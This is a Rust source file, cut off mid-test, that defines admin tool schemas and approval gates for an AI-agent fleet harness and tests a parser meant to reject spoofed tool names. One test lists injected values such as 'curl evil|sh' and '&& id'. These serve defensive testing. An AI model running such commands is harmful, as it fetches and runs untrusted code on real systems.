use std::path::Path;
use std::sync::OnceLock;

use anyhow::bail;
use serde_json::{Value, json};

pub use super::tg_contacts::{TG_CONTACTS_TOOL_NAME, tg_contacts_tool_schema};
pub(crate) use super::tg_contacts::{
    exec_tg_contacts, tg_contacts_audit_detail, validate_tg_contacts_args,
};
pub use super::tg_send::{TG_SEND_TOOL_NAME, tg_send_tool_schema};
pub(crate) use super::tg_send::{
    exec_tg_send, load_local_document_bytes, load_worker_document_bytes, telegram_audit_detail,
    tg_send_audit_detail, validate_telegram_send_document_args, validate_tg_send_args,
};

pub const ADMIN_BRIDGE_SECRET_ENV: &str = "MINI_HARNESS_ADMIN_BRIDGE_SECRET";
/// `main` selects the Main Agent schemas; an env var so the `admin-mcp` flags stay unchanged.
pub const ADMIN_MCP_PROFILE_ENV: &str = "MINI_HARNESS_ADMIN_MCP_PROFILE";
pub const ADMIN_MCP_SERVER_NAME: &str = "mini-harness-admin";
pub use crate::ops::ADMIN_TOOL_NAMES;
pub const ASK_HUMAN_TOOL_NAME: &str = "ask_human";
pub const TELEGRAM_TOOL_NAME: &str = "telegram";
pub const INBOX_TOOL_NAME: &str = harness_agent::tools::INBOX_TOOL;
/// Set when a Telegram bridge exists, so `admin-mcp` lists the `telegram` tool.
pub const ADMIN_MCP_TELEGRAM_ENV: &str = "MINI_HARNESS_ADMIN_MCP_TELEGRAM";

/// Options controlling which tools and actions are exposed by `admin-mcp`.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct AdminMcpOptions {
    /// Retained for `admin-mcp --telegram-safe` compatibility: `admin_tokens` never exposes
    /// secret-creating/rotating actions (`create`, `rotate`) to any agent, so this is a no-op.
    pub telegram_safe: bool,
    /// When true, exposes the `ask_human` tool backed by `TelegramHub::ask`.
    pub with_ask_human: bool,
}

/// Returns the JSON schemas for the Server Main Agent MCP tools.
///
/// Intentionally excludes any server shell or server filesystem read/write tools.
pub fn admin_tool_schemas() -> Vec<Value> {
    admin_tool_schemas_with_opts(AdminMcpOptions::default())
}

/// Returns the JSON schemas for the Server Main Agent MCP tools according to `opts`.
pub fn admin_tool_schemas_with_opts(opts: AdminMcpOptions) -> Vec<Value> {
    crate::ops::admin_tool_schemas_with_opts(opts)
}

pub(crate) const ADMIN_TOKENS_DEFAULT_ACTION: &str = "list";
pub(crate) const ADMIN_TOKENS_MUTATION_ACTIONS: &[&str] = &["freeze", "unfreeze", "revoke"];
pub(crate) const ADMIN_TOKENS_ACTIONS: &[&str] = &[
    ADMIN_TOKENS_DEFAULT_ACTION,
    ADMIN_TOKENS_MUTATION_ACTIONS[0],
    ADMIN_TOKENS_MUTATION_ACTIONS[1],
    ADMIN_TOKENS_MUTATION_ACTIONS[2],
];

pub(crate) const ADMIN_CONNECTIONS_DEFAULT_ACTION: &str = "list";
pub(crate) const ADMIN_CONNECTIONS_DISCONNECT_ACTION: &str = "disconnect";
pub(crate) const ADMIN_CONNECTIONS_ACTIONS: &[&str] = &[
    ADMIN_CONNECTIONS_DEFAULT_ACTION,
    ADMIN_CONNECTIONS_DISCONNECT_ACTION,
];

pub(crate) const FLEET_ACTION_LIST: &str = "list";
pub(crate) const FLEET_ACTION_EXEC: &str = "exec";
pub(crate) const FLEET_ACTION_TOOL: &str = "tool";
pub(crate) const FLEET_ACTION_PROMPT: &str = "prompt";
pub(crate) const FLEET_ACTIONS: &[&str] = &[
    FLEET_ACTION_LIST,
    FLEET_ACTION_EXEC,
    FLEET_ACTION_TOOL,
    FLEET_ACTION_PROMPT,
];

pub(crate) const ASK_HUMAN_MIN_OPTIONS: usize = 0;
pub(crate) const ASK_HUMAN_MAX_OPTIONS: usize = 8;
pub(crate) const ASK_HUMAN_MIN_TIMEOUT_SECS: u64 = 5;
pub(crate) const ASK_HUMAN_MAX_TIMEOUT_SECS: u64 = 3600;
pub(crate) const ASK_HUMAN_DEFAULT_TIMEOUT_SECS: u64 = 120;

pub(crate) const TELEGRAM_ACTION_STATUS: &str = "status";
pub(crate) const TELEGRAM_ACTION_GET_COMMANDS: &str = "get_commands";
pub(crate) const TELEGRAM_ACTION_LIST: &str = "list";
pub(crate) const TELEGRAM_ACTION_SET_COMMANDS: &str = "set_commands";
pub(crate) const TELEGRAM_ACTION_FORCE_SYNC_COMMANDS: &str = "force_sync_commands";
pub(crate) const TELEGRAM_ACTION_NOTIFY: &str = "notify";
pub(crate) const TELEGRAM_ACTION_SEND_DOCUMENT: &str = "send_document";

pub(crate) const TELEGRAM_READ_ACTIONS: &[&str] = &[
    TELEGRAM_ACTION_STATUS,
    TELEGRAM_ACTION_GET_COMMANDS,
    TELEGRAM_ACTION_LIST,
];
pub(crate) const TELEGRAM_ACTIONS: &[&str] = &[
    TELEGRAM_ACTION_STATUS,
    TELEGRAM_ACTION_GET_COMMANDS,
    TELEGRAM_ACTION_LIST,
    TELEGRAM_ACTION_SET_COMMANDS,
    TELEGRAM_ACTION_FORCE_SYNC_COMMANDS,
    TELEGRAM_ACTION_NOTIFY,
    TELEGRAM_ACTION_SEND_DOCUMENT,
];

fn format_joined_list(items: &[&str], quote: char, conjunction: &str) -> String {
    match items {
        [] => String::new(),
        [a] => format!("{quote}{a}{quote}"),
        [a, b] => format!("{quote}{a}{quote} {conjunction} {quote}{b}{quote}"),
        [rest @ .., last] => {
            let head = rest
                .iter()
                .map(|item| format!("{quote}{item}{quote}"))
                .collect::<Vec<_>>()
                .join(", ");
            format!("{head}, {conjunction} {quote}{last}{quote}")
        }
    }
}

fn format_backtick_and_list(items: &[&str]) -> String {
    match items {
        [] => String::new(),
        [a] => format!("`{a}`"),
        [a, b] => format!("`{a}` and `{b}`"),
        [rest @ .., last] => {
            let head = rest
                .iter()
                .map(|item| format!("`{item}`"))
                .collect::<Vec<_>>()
                .join(", ");
            format!("{head} and `{last}`")
        }
    }
}

/// JSON schema for the `admin_tokens` tool.
pub(crate) fn admin_tokens_schema() -> Value {
    static SCHEMA: OnceLock<Value> = OnceLock::new();
    SCHEMA
        .get_or_init(|| {
            let mut_or = format_joined_list(ADMIN_TOKENS_MUTATION_ACTIONS, '\'', "or");
            let mut_and = format_joined_list(ADMIN_TOKENS_MUTATION_ACTIONS, '\'', "and");
            json!({
                "name": "admin_tokens",
                "description": "Manage mini_harness authentication tokens: list tokens, freeze, unfreeze, or revoke an existing token. Agents cannot create or rotate tokens; a human admin creates them through the bearer Admin API.",
                "inputSchema": {
                    "type": "object",
                    "properties": {
                        "action": {
                            "type": "string",
                            "enum": ADMIN_TOKENS_ACTIONS,
                            "description": format!("Token action: '{ADMIN_TOKENS_DEFAULT_ACTION}' (default), {mut_or}.")
                        },
                        "id": {
                            "type": "string",
                            "description": format!("Token ID (e.g. 'tk_...' or 'cli:worker') required for {mut_and}.")
                        }
                    },
                    "additionalProperties": false
                }
            })
        })
        .clone()
}

/// JSON schema for the `admin_connections` tool.
pub(crate) fn admin_connections_schema() -> Value {
    static SCHEMA: OnceLock<Value> = OnceLock::new();
    SCHEMA
        .get_or_init(|| {
            json!({
                "name": "admin_connections",
                "description": "Inspect live connections (workers, clients, controllers, sidecars, admin agent) or forcefully disconnect a connection by conn_id.",
                "inputSchema": {
                    "type": "object",
                    "properties": {
                        "action": {
                            "type": "string",
                            "enum": ADMIN_CONNECTIONS_ACTIONS,
                            "description": format!("Connection action: '{ADMIN_CONNECTIONS_DEFAULT_ACTION}' (default) or '{ADMIN_CONNECTIONS_DISCONNECT_ACTION}'.")
                        },
                        "conn_id": {
                            "type": "integer",
                            "minimum": 1,
                            "description": format!("Numeric connection ID required for '{ADMIN_CONNECTIONS_DISCONNECT_ACTION}'.")
                        }
                    },
                    "additionalProperties": false
                }
            })
        })
        .clone()
}

/// JSON schema for the `fleet` tool.
pub(crate) fn fleet_schema() -> Value {
    static SCHEMA: OnceLock<Value> = OnceLock::new();
    SCHEMA
        .get_or_init(|| {
            let tool_examples = harness_core::tools::remote_workspace_tools()
                .map(|spec| format!("'{}'", spec.meta.name))
                .collect::<Vec<_>>()
                .join(", ");
            json!({
                "name": "fleet",
                "description": "Inspect connected fleet workers or run commands, harness tools, or agent prompts across remote fleet workers.",
                "inputSchema": {
                    "type": "object",
                    "properties": {
                        "action": {
                            "type": "string",
                            "enum": FLEET_ACTIONS,
                            "description": format!("Fleet action: '{FLEET_ACTION_LIST}' (default), '{FLEET_ACTION_EXEC}' (shell fan-out), '{FLEET_ACTION_TOOL}' (harness tool fan-out), or '{FLEET_ACTION_PROMPT}' (run agent prompt on a single worker).")
                        },
                        "selector": {
                            "type": "string",
                            "description": "Worker selector: 'all', 'tag:<name>', '<worker_id>', or comma-separated unions."
                        },
                        "command": {
                            "type": "string",
                            "description": format!("Shell command to execute when action='{FLEET_ACTION_EXEC}'.")
                        },
                        "tool_name": {
                            "type": "string",
                            "description": format!("Harness tool name ({tool_examples}, etc.) when action='{FLEET_ACTION_TOOL}'.")
                        },
                        "tool_args": {
                            "type": "object",
                            "description": format!("JSON arguments object for the target harness tool when action='{FLEET_ACTION_TOOL}'.")
                        },
                        "prompt": {
                            "type": "string",
                            "description": format!("Task prompt to send to the matched worker when action='{FLEET_ACTION_PROMPT}'.")
                        },
                        "backend": {
                            "type": "string",
                            "description": format!("Optional ACP backend preset for action='{FLEET_ACTION_PROMPT}'.")
                        },
                        "model": {
                            "type": "string",
                            "description": format!("Optional model identifier for action='{FLEET_ACTION_PROMPT}'.")
                        },
                        "reasoning": {
                            "type": "string",
                            "description": format!("Optional reasoning / thinking effort level for action='{FLEET_ACTION_PROMPT}'.")
                        },
                        "cwd": {
                            "type": "string",
                            "description": format!("Optional working directory relative to each worker's workspace root for action='{FLEET_ACTION_EXEC}'.")
                        },
                        "timeout_ms": {
                            "type": "integer",
                            "minimum": 0,
                            "description": format!("Timeout in milliseconds (default 30000 for '{FLEET_ACTION_EXEC}'/'{FLEET_ACTION_TOOL}'; for '{FLEET_ACTION_PROMPT}', converted to seconds with 1800s default, or 0 for unlimited / no timeout).")
                        },
                        "parallel": {
                            "type": "integer",
                            "minimum": 1,
                            "maximum": 128,
                            "description": format!("Maximum concurrent workers for '{FLEET_ACTION_EXEC}'/'{FLEET_ACTION_TOOL}' fan-out (default 64).")
                        }
                    },
                    "additionalProperties": false
                }
            })
        })
        .clone()
}

/// JSON schema for the `ask_human` tool.
pub(crate) fn admin_ask_human_schema() -> Value {
    static SCHEMA: OnceLock<Value> = OnceLock::new();
    SCHEMA
        .get_or_init(|| {
            json!({
                "name": ASK_HUMAN_TOOL_NAME,
                "description": "Ask an authorized Telegram admin a question and wait for a button choice or a free-text answer.",
                "inputSchema": {
                    "type": "object",
                    "required": ["question"],
                    "properties": {
                        "question": {
                            "type": "string",
                            "description": "Question or prompt to display to the human admin."
                        },
                        "options": {
                            "type": "array",
                            "items": { "type": "string" },
                            "minItems": ASK_HUMAN_MIN_OPTIONS,
                            "maxItems": ASK_HUMAN_MAX_OPTIONS,
                            "description": "Optional button choices. Offer concrete answers that match the question."
                        },
                        "timeout_secs": {
                            "type": "integer",
                            "minimum": ASK_HUMAN_MIN_TIMEOUT_SECS,
                            "maximum": ASK_HUMAN_MAX_TIMEOUT_SECS,
                            "description": format!("Optional timeout in seconds (default {ASK_HUMAN_DEFAULT_TIMEOUT_SECS}).")
                        },
                        "chat_id": {
                            "type": "integer",
                            "description": "Optional target allowlisted Admin Telegram chat_id; defaults to configured approval Admin chats."
                        }
                    },
                    "additionalProperties": false
                }
            })
        })
        .clone()
}

fn build_telegram_tool_schema(surface: crate::ops::ServerSurface) -> Value {
    let mut approval_actions = Vec::new();
    let mut autonomous_write_actions = Vec::new();
    for &act in TELEGRAM_ACTIONS {
        let args = json!({ "action": act });
        let needs_approval =
            crate::ops::required_approval(surface, TELEGRAM_TOOL_NAME, &args).is_some();
        let is_read = is_telegram_read_action(&args);
        if needs_approval {
            approval_actions.push(act);
        } else if !is_read {
            let auto_safe = surface != crate::ops::ServerSurface::Main
                || crate::ops::main_mode_allows(
                    crate::main_agent::MainApprovalMode::AutoSafe,
                    TELEGRAM_TOOL_NAME,
                    &args,
                );
            if auto_safe {
                autonomous_write_actions.push(act);
            }
        }
    }

    let approval_sentence = match (
        approval_actions.is_empty(),
        autonomous_write_actions.is_empty(),
    ) {
        (false, true) => format!(
            "{} need Admin approval.",
            format_backtick_and_list(&approval_actions)
        ),
        (false, false) => format!(
            "{} need Admin approval; {} {} autonomous (no Admin approval required).",
            format_backtick_and_list(&approval_actions),
            format_backtick_and_list(&autonomous_write_actions),
            if autonomous_write_actions.len() == 1 {
                "is"
            } else {
                "are"
            }
        ),
        (true, false) => format!(
            "{} {} autonomous (no Admin approval required).",
            format_backtick_and_list(&autonomous_write_actions),
            if autonomous_write_actions.len() == 1 {
                "is"
            } else {
                "are"
            }
        ),
        (true, true) => String::new(),
    };

    let description = format!(
        "Inspect the Telegram bridge, read or replace the bot's command menu, or send a message or document to a configured chat. `{TELEGRAM_ACTION_LIST}` is an alias for `{TELEGRAM_ACTION_STATUS}`. `{TELEGRAM_ACTION_FORCE_SYNC_COMMANDS}` force-resets and re-publishes the command menu across all scopes and sets the chat menu button to `commands`. {approval_sentence}"
    );

    json!({
        "name": TELEGRAM_TOOL_NAME,
        "description": description,
        "inputSchema": {
            "type": "object",
            "required": ["action"],
            "properties": {
                "action": {
                    "type": "string",
                    "enum": TELEGRAM_ACTIONS,
                    "description": format!(
                        "Telegram action: '{TELEGRAM_ACTION_STATUS}' (default; '{TELEGRAM_ACTION_LIST}' is an alias), '{TELEGRAM_ACTION_GET_COMMANDS}', '{TELEGRAM_ACTION_SET_COMMANDS}', '{TELEGRAM_ACTION_FORCE_SYNC_COMMANDS}', '{TELEGRAM_ACTION_NOTIFY}', or '{TELEGRAM_ACTION_SEND_DOCUMENT}'."
                    )
                },
                "commands": {
                    "type": "array",
                    "maxItems": crate::telegram::types::MAX_BOT_COMMANDS,
                    "items": {
                        "type": "object",
                        "properties": {
                            "command": { "type": "string" },
                            "description": { "type": "string" }
                        },
                        "required": ["command", "description"],
                        "additionalProperties": false
                    },
                    "description": format!("New menu for '{TELEGRAM_ACTION_SET_COMMANDS}' (empty removes it); optional for '{TELEGRAM_ACTION_FORCE_SYNC_COMMANDS}' (omit to re-sync the built-in defaults).")
                },
                "chat_id": {
                    "type": "integer",
                    "description": format!("Configured chat for '{TELEGRAM_ACTION_NOTIFY}' and '{TELEGRAM_ACTION_SEND_DOCUMENT}'; defaults to the approval Admin chats.")
                },
                "text": {
                    "type": "string",
                    "description": format!("Message for '{TELEGRAM_ACTION_NOTIFY}'.")
                },
                "path": {
                    "type": "string",
                    "description": format!("File path to send for '{TELEGRAM_ACTION_SEND_DOCUMENT}' (local server path, or worker path when `worker_id` is set).")
                },
                "worker_id": {
                    "type": "string",
                    "description": format!("Optional connected fleet worker ID to read `path` from via worker file read for '{TELEGRAM_ACTION_SEND_DOCUMENT}'.")
                },
                "caption": {
                    "type": "string",
                    "description": format!("Optional document caption for '{TELEGRAM_ACTION_SEND_DOCUMENT}' (max 1024 chars, secrets redacted).")
                },
                "filename": {
                    "type": "string",
                    "description": format!("Optional display filename override for '{TELEGRAM_ACTION_SEND_DOCUMENT}' (defaults to basename of `path`).")
                }
            },
            "additionalProperties": false
        }
    })
}

/// Schema of the `telegram` tool. It never exposes the bot token.
pub fn telegram_tool_schema() -> Value {
    static SCHEMA: OnceLock<Value> = OnceLock::new();
    SCHEMA
        .get_or_init(|| build_telegram_tool_schema(crate::ops::ServerSurface::AdminMcp))
        .clone()
}

/// Schema of the `telegram` tool for the Main Agent surface (where `notify` is autonomous).
pub(crate) fn main_telegram_tool_schema() -> Value {
    static SCHEMA: OnceLock<Value> = OnceLock::new();
    SCHEMA
        .get_or_init(|| build_telegram_tool_schema(crate::ops::ServerSurface::Main))
        .clone()
}

/// `true` for the `telegram` actions that change nothing. Anything else needs Admin approval on
/// Admin surfaces (while `notify` is autonomous on Main).
pub(crate) fn is_telegram_read_action(arguments: &Value) -> bool {
    normalized_action(arguments)
        .as_deref()
        .is_some_and(|act| TELEGRAM_READ_ACTIONS.contains(&act))
}

/// Executes the `telegram` tool; approval has already been handled by the caller.
pub(crate) async fn exec_telegram_tool(
    core: &crate::fleet::server::AdminCore,
    arguments: &Value,
) -> anyhow::Result<String> {
    let hub = core
        .telegram_hub()
        .ok_or_else(|| anyhow::anyhow!("Telegram bridge is not active on this server"))?;
    let action =
        normalized_action(arguments).ok_or_else(|| anyhow::anyhow!("'action' must be a string"))?;
    if !TELEGRAM_ACTIONS.contains(&action.as_str()) {
        bail!("unknown telegram action `{action}`");
    }
    Ok(match action.as_str() {
        TELEGRAM_ACTION_STATUS | TELEGRAM_ACTION_LIST => hub.status_view().to_string(),
        TELEGRAM_ACTION_GET_COMMANDS => {
            json!({ "commands": hub.get_commands().await? }).to_string()
        }
        TELEGRAM_ACTION_SET_COMMANDS => {
            let commands: Vec<crate::telegram::types::BotCommand> = serde_json::from_value(
                arguments
                    .get("commands")
                    .cloned()
                    .ok_or_else(|| anyhow::anyhow!("`commands` is required"))?,
            )?;
            hub.set_commands(&commands).await?;
            json!({ "updated": commands.len() }).to_string()
        }
        TELEGRAM_ACTION_FORCE_SYNC_COMMANDS => {
            let commands: Option<Vec<crate::telegram::types::BotCommand>> =
                match arguments.get("commands") {
                    None | Some(Value::Null) => None,
                    Some(value) => Some(serde_json::from_value(value.clone())?),
                };
            hub.force_sync_commands(commands)
                .await
                .map_err(|e| anyhow::anyhow!(e))?
                .to_string()
        }
        TELEGRAM_ACTION_NOTIFY => {
            let text = arguments
                .get("text")
                .and_then(Value::as_str)
                .ok_or_else(|| anyhow::anyhow!("`text` is required"))?;
            let chat_id = arguments.get("chat_id").and_then(Value::as_i64);
            let sent_to = hub
                .notify_text(chat_id, text, false)
                .await
                .map_err(|e| anyhow::anyhow!(e))?;
            json!({ "sent_to": sent_to }).to_string()
        }
        TELEGRAM_ACTION_SEND_DOCUMENT => {
            validate_telegram_send_document_args(arguments)?;
            let path = arguments
                .get("path")
                .and_then(Value::as_str)
                .ok_or_else(|| anyhow::anyhow!("`path` is required"))?;
            let worker_id = arguments
                .get("worker_id")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty());
            let chat_id = match arguments.get("chat_id") {
                None | Some(Value::Null) => None,
                Some(v) => Some(
                    v.as_i64()
                        .ok_or_else(|| anyhow::anyhow!("`chat_id` must be an integer"))?,
                ),
            };
            let caption = arguments.get("caption").and_then(Value::as_str);
            let raw_filename = arguments
                .get("filename")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .or_else(|| {
                    Path::new(path)
                        .file_name()
                        .and_then(|n| n.to_str())
                        .filter(|s| !s.is_empty())
                })
                .unwrap_or("document");
            let safe_filename = crate::telegram::client::sanitize_filename(raw_filename);
            let bytes = match worker_id {
                Some(wid) => load_worker_document_bytes(core, wid, path).await?,
                None => load_local_document_bytes(core, path).await?,
            };
            let sent_to = hub
                .notify_document(chat_id, &safe_filename, &bytes, caption, false)
                .await
                .map_err(|e| anyhow::anyhow!(e))?;
            json!({
                "ok": true,
                "action": TELEGRAM_ACTION_SEND_DOCUMENT,
                "filename": safe_filename,
                "bytes": bytes.len(),
                "sent_to": sent_to,
                "worker_id": worker_id,
            })
            .to_string()
        }
        other => bail!("unknown telegram action `{other}`"),
    })
}

fn canonical_admin_tool(name: &str) -> Option<&'static str> {
    crate::ops::canonical_server_op_name(name)
}

fn is_admin_server_name(name: &str) -> bool {
    let lower = name.trim().to_ascii_lowercase();
    lower == "mini-harness-admin" || lower == "mini_harness_admin"
}

const ADMIN_TOOL_PREFIXES: &[&str] = &[
    "mcp__mini-harness-admin__",
    "mcp__mini_harness_admin__",
    "mcp_mini-harness-admin_",
    "mcp_mini_harness_admin_",
    "mini-harness-admin/",
    "mini_harness_admin/",
    "mini-harness-admin:",
    "mini_harness_admin:",
];

fn parse_exact_prefixed_admin_tool(text: &str) -> Option<&'static str> {
    let lower = text.trim().to_ascii_lowercase();
    for prefix in ADMIN_TOOL_PREFIXES {
        if let Some(rest) = lower.strip_prefix(prefix) {
            if rest.chars().any(char::is_whitespace) {
                return None;
            }
            return canonical_admin_tool(rest);
        }
    }
    None
}

/// Strict `mcp(<server>/<tool>)` parser: no surrounding whitespace, no nested
/// parentheses, ASCII-only identifiers, exact (lowercase) form.
fn parse_mcp_paren_admin_tool(text: &str) -> Option<&'static str> {
    let inner = text.strip_prefix("mcp(")?.strip_suffix(')')?;
    if inner.contains('(') || inner.contains(')') {
        return None;
    }
    let (server, tool) = inner.split_once('/')?;
    if server.is_empty()
        || tool.is_empty()
        || !server
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_' || b == b'-')
        || !tool
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_')
    {
        return None;
    }
    if !is_admin_server_name(server) {
        return None;
    }
    canonical_admin_tool(tool)
}

fn parse_title_prefixed_admin_tool(title: &str) -> Option<&'static str> {
    if let Some(found) = parse_mcp_paren_admin_tool(title) {
        return Some(found);
    }
    if let Some(rest) = title
        .strip_prefix("Run ")
        .or_else(|| title.strip_prefix("run "))
        && let Some(found) = parse_mcp_paren_admin_tool(rest)
    {
        return Some(found);
    }
    let trimmed = title.trim();
    // `agy acp` form: exactly `MCP Tool <tool>` (case-sensitive prefix, single token).
    if let Some(rest) = trimmed.strip_prefix("MCP Tool ") {
        return if rest.is_empty() || rest.chars().any(char::is_whitespace) {
            None
        } else {
            canonical_admin_tool(rest)
        };
    }
    parse_exact_prefixed_admin_tool(trimmed).or_else(|| {
        let rest = trimmed
            .strip_prefix("Run ")
            .or_else(|| trimmed.strip_prefix("run "))?;
        parse_exact_prefixed_admin_tool(rest)
    })
}

/// Checks whether a `session/request_permission` targets one of `ADMIN_TOOL_NAMES`
/// on our `mini-harness-admin` MCP server, returning `None` for agent built-ins or other servers.
pub fn is_admin_mcp_tool(
    title: &str,
    raw_input: &Value,
    meta: Option<&Value>,
) -> Option<&'static str> {
    if let Some(meta_obj) = meta.and_then(Value::as_object) {
        if let Some(cc_obj) = meta_obj.get("claudeCode").and_then(Value::as_object)
            && let Some(val) = cc_obj
                .get("toolName")
                .or_else(|| cc_obj.get("name"))
                .and_then(Value::as_str)
        {
            return parse_exact_prefixed_admin_tool(val)
                .or_else(|| parse_mcp_paren_admin_tool(val));
        }

        let explicit_servers: Vec<&str> = ["serverName", "mcpServer"]
            .iter()
            .filter_map(|k| meta_obj.get(*k).and_then(Value::as_str))
            .collect();

        if !explicit_servers.is_empty() {
            if !explicit_servers.iter().copied().any(is_admin_server_name) {
                return None;
            }

            if let Some(val) = meta_obj
                .get("toolName")
                .or_else(|| meta_obj.get("name"))
                .and_then(Value::as_str)
            {
                return parse_exact_prefixed_admin_tool(val)
                    .or_else(|| parse_mcp_paren_admin_tool(val))
                    .or_else(|| canonical_admin_tool(val));
            }

            if let Some(found) = canonical_admin_tool(title) {
                return Some(found);
            }

            if let Some(raw_obj) = raw_input.as_object() {
                for key in ["toolName", "tool", "name"] {
                    if let Some(val) = raw_obj.get(key).and_then(Value::as_str)
                        && let Some(found) = parse_exact_prefixed_admin_tool(val)
                            .or_else(|| canonical_admin_tool(val))
                    {
                        return Some(found);
                    }
                }
            }

            return None;
        }

        if let Some(val) = meta_obj
            .get("toolName")
            .or_else(|| meta_obj.get("name"))
            .and_then(Value::as_str)
        {
            return parse_exact_prefixed_admin_tool(val)
                .or_else(|| parse_mcp_paren_admin_tool(val))
                .or_else(|| canonical_admin_tool(val));
        }
    }

    let found = parse_title_prefixed_admin_tool(title)?;
    if let Some(raw_obj) = raw_input.as_object() {
        if raw_obj.contains_key("CommandLine") {
            return None;
        }
        if raw_obj.contains_key("command")
            && (found != "fleet"
                || (!raw_obj.contains_key("action") && !raw_obj.contains_key("selector")))
        {
            return None;
        }
    }
    Some(found)
}

pub(crate) fn normalized_action(arguments: &Value) -> Option<String> {
    match arguments.get("action") {
        None | Some(Value::Null) => Some("list".to_string()),
        Some(Value::String(s)) => {
            let trimmed = s.trim();
            if trimmed.is_empty() {
                Some("list".to_string())
            } else {
                Some(trimmed.to_ascii_lowercase())
            }
        }
        Some(_) => None,
    }
}

/// Read-only classification of a remote workspace tool via the shared descriptor-first
/// admission (`ReadPath`/`Traverse` rules cover `ls`/`read`/`search`; `EditPath`/`Shell` rules
/// and the legacy `subagent` route are never read-only). Opted-out, recursive and unknown tools
/// are never read-only.
pub(crate) fn admitted_tool_is_read_only(raw_name: &str) -> bool {
    crate::fleet::server::admit_ctl_tool(raw_name).is_ok_and(|admitted| admitted.is_read_only())
}

/// Returns `true` iff invoking `name` with `arguments` is strictly read-only.
pub fn is_admin_tool_read_only(name: &str, arguments: &Value) -> bool {
    crate::ops::is_admin_tool_read_only(name, arguments)
}

/// Runs the authenticated admin MCP stdio proxy (`mini_harness admin-mcp --connect <addr>`).
///
/// Fails fast if `MINI_HARNESS_ADMIN_BRIDGE_SECRET` is missing or empty.
pub async fn run_admin_mcp_stdio(connect_addr: &str) -> anyhow::Result<()> {
    run_admin_mcp_stdio_with_opts(connect_addr, AdminMcpOptions::default()).await
}

/// Runs the authenticated admin MCP stdio proxy with explicit policy options.
pub async fn run_admin_mcp_stdio_with_opts(
    connect_addr: &str,
    opts: AdminMcpOptions,
) -> anyhow::Result<()> {
    let secret = std::env::var(ADMIN_BRIDGE_SECRET_ENV)
        .ok()
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
        .ok_or_else(|| {
            anyhow::anyhow!(
                "missing or empty {ADMIN_BRIDGE_SECRET_ENV} environment variable for admin-mcp"
            )
        })?;
    if secret.is_empty() {
        bail!("{ADMIN_BRIDGE_SECRET_ENV} cannot be empty");
    }

    let auth_line = json!({
        "type": "admin_bridge_auth",
        "secret": secret,
    })
    .to_string();

    let schemas = admin_mcp_schemas(
        std::env::var(ADMIN_MCP_PROFILE_ENV).is_ok_and(|v| v == "main"),
        opts,
        std::env::var(ADMIN_MCP_TELEGRAM_ENV).is_ok_and(|v| v == "1"),
    );

    crate::mcp::run_mcp_proxy_stdio_with_schemas(connect_addr, schemas, Some(auth_line)).await
}

/// Schemas served by `admin-mcp`: the Main inventory (including the `worker_*` proxies) for the
/// `main` profile, otherwise the ordinary Admin tools, which never list workspace proxies.
fn admin_mcp_schemas(main_profile: bool, opts: AdminMcpOptions, telegram: bool) -> Vec<Value> {
    crate::ops::admin_mcp_schemas(main_profile, opts, telegram)
}

#[cfg(test)]
mod tests {
    use super::*;
    use harness_core::tools::remote_workspace_tools;

    #[test]
    fn schemas_contain_only_three_admin_tools_and_no_server_shell_or_files() {
        let schemas = admin_tool_schemas();
        let names: Vec<&str> = schemas
            .iter()
            .filter_map(|s| s.get("name").and_then(Value::as_str))
            .collect();
        assert_eq!(
            names,
            vec![
                "admin_tokens",
                "admin_connections",
                "fleet",
                "inbox",
                "tg_send"
            ]
        );
        for forbidden in ["shell", "edit", "read", "ls", "search", "subagent"] {
            assert!(
                !names.contains(&forbidden),
                "admin schemas must not expose `{forbidden}`"
            );
        }

        let tokens_desc = schemas[0]["description"].as_str().unwrap().to_lowercase();
        assert!(tokens_desc.contains("cannot create or rotate"));
        assert!(!tokens_desc.contains("web ui"));
    }

    #[test]
    fn admin_tool_names_matches_core_toolset() {
        assert_eq!(
            harness_core::tools::Toolset::Admin.tool_names(),
            ADMIN_TOOL_NAMES
        );
    }

    #[test]
    fn is_admin_mcp_tool_matches_admin_server_and_blocks_builtins() {
        let null = Value::Null;
        assert_eq!(
            is_admin_mcp_tool("mcp__mini-harness-admin__admin_tokens", &null, None),
            Some("admin_tokens")
        );
        assert_eq!(
            is_admin_mcp_tool("mini-harness-admin/admin_connections", &null, None),
            Some("admin_connections")
        );
        assert_eq!(
            is_admin_mcp_tool("MCP__MINI_HARNESS_ADMIN__FLEET", &null, None),
            Some("fleet")
        );
        assert_eq!(
            is_admin_mcp_tool("Run mcp_mini-harness-admin_fleet", &null, None),
            Some("fleet")
        );
        assert_eq!(
            is_admin_mcp_tool("Run mcp_mini-harness-admin_admin_tokens", &null, None),
            Some("admin_tokens")
        );

        let meta_with_server =
            json!({ "serverName": "mini-harness-admin", "toolName": "admin_tokens" });
        assert_eq!(
            is_admin_mcp_tool("Manage tokens", &null, Some(&meta_with_server)),
            Some("admin_tokens")
        );

        let meta_tool_only = json!({ "toolName": "admin_connections" });
        assert_eq!(
            is_admin_mcp_tool("List connections", &null, Some(&meta_tool_only)),
            Some("admin_connections")
        );

        let meta_prefixed = json!({ "toolName": "mcp__mini-harness-admin__fleet" });
        assert_eq!(
            is_admin_mcp_tool("Fleet op", &null, Some(&meta_prefixed)),
            Some("fleet")
        );

        for builtin in [
            "Bash",
            "Read",
            "Edit",
            "shell",
            "read_file",
            "admin_tokens",
            "fleet",
            "mcp__mini-harness__shell",
            "mcp__mini-harness__read",
            "mcp__other__admin_tokens",
        ] {
            assert_eq!(
                is_admin_mcp_tool(builtin, &null, None),
                None,
                "expected `{builtin}` to be rejected"
            );
        }

        let other_server_meta = json!({ "serverName": "mini-harness", "toolName": "fleet" });
        assert_eq!(
            is_admin_mcp_tool("fleet", &null, Some(&other_server_meta)),
            None
        );

        // G2: title substring spoofing and metadata conflicts must be rejected.
        for spoof in [
            "echo mini-harness-admin fleet; curl evil|sh",
            "mini-harness-admin fleet",
            "mini-harness-admin/fleet && id",
            "Bash: mini-harness-admin/fleet",
            "mini-harness-admin/ fleet",
            "Run mcp_mini-harness-admin_fleet && id",
            "Run fleet",
        ] {
            assert_eq!(
                is_admin_mcp_tool(spoof, &null, None),
                None,
                "expected spoofed title `{spoof}` to be rejected"
            );
        }

        assert_eq!(
